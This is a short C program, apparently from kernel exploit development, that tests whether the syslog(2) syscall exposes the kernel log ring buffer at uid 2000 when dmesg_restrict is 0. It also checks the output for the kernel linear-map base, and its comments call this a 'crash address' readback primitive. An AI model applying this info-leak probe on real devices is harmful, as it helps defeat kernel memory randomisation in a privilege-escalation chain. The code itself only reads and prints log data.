/* Is the syslog(2) syscall a usable OOPS readback channel at uid 2000?
 *
 * /dev/kmsg is EPERM and the console does not carry kernel output, but the
 * syslog(2) syscall (a.k.a. klogctl) is a *separate* path into the same ring
 * buffer.  Its access check is CAP_SYSLOG **unless** kernel.dmesg_restrict is 0,
 * in which case any process may read it.
 *
 * So: read /proc/sys/kernel/dmesg_restrict, then try SYSLOG_ACTION_READ_ALL.
 * If that works, the crash-address readback channel is back and the whole
 * "crash address encodes *(P)" primitive becomes usable at uid 2000.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/syscall.h>
#include <unistd.h>

#define SYSLOG_ACTION_READ_ALL   3
#define SYSLOG_ACTION_SIZE_BUFFER 10

int main(void)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    if (setgid(2000) || setuid(2000)) { printf("[sl] setuid failed\n"); return 1; }
    printf("[sl] uid=%d\n", getuid());

    char b[64] = {0};
    int fd = open("/proc/sys/kernel/dmesg_restrict", O_RDONLY);
    if (fd >= 0) { read(fd, b, sizeof b - 1); close(fd); }
    printf("[sl] dmesg_restrict = %s", b[0] ? b : "(unreadable)\n");

    int size = syscall(__NR_syslog, SYSLOG_ACTION_SIZE_BUFFER, NULL, 0);
    printf("[sl] SYSLOG_ACTION_SIZE_BUFFER -> %d (%s)\n", size,
           size < 0 ? strerror(errno) : "ok");

    char *buf = malloc(65536);
    if (!buf) return 1;
    memset(buf, 0, 65536);
    errno = 0;
    int n = syscall(__NR_syslog, SYSLOG_ACTION_READ_ALL, buf, 65536);
    printf("[sl] SYSLOG_ACTION_READ_ALL -> %d (%s)\n", n,
           n < 0 ? strerror(errno) : "ok");
    if (n > 0) {
        printf("[sl] first 200 bytes:\n%.200s\n", buf);
        if (strstr(buf, "memory  :"))
            printf("[sl] *** CONTAINS 'memory  :' -> linear base readable! ***\n");
    }
    return 0;
}
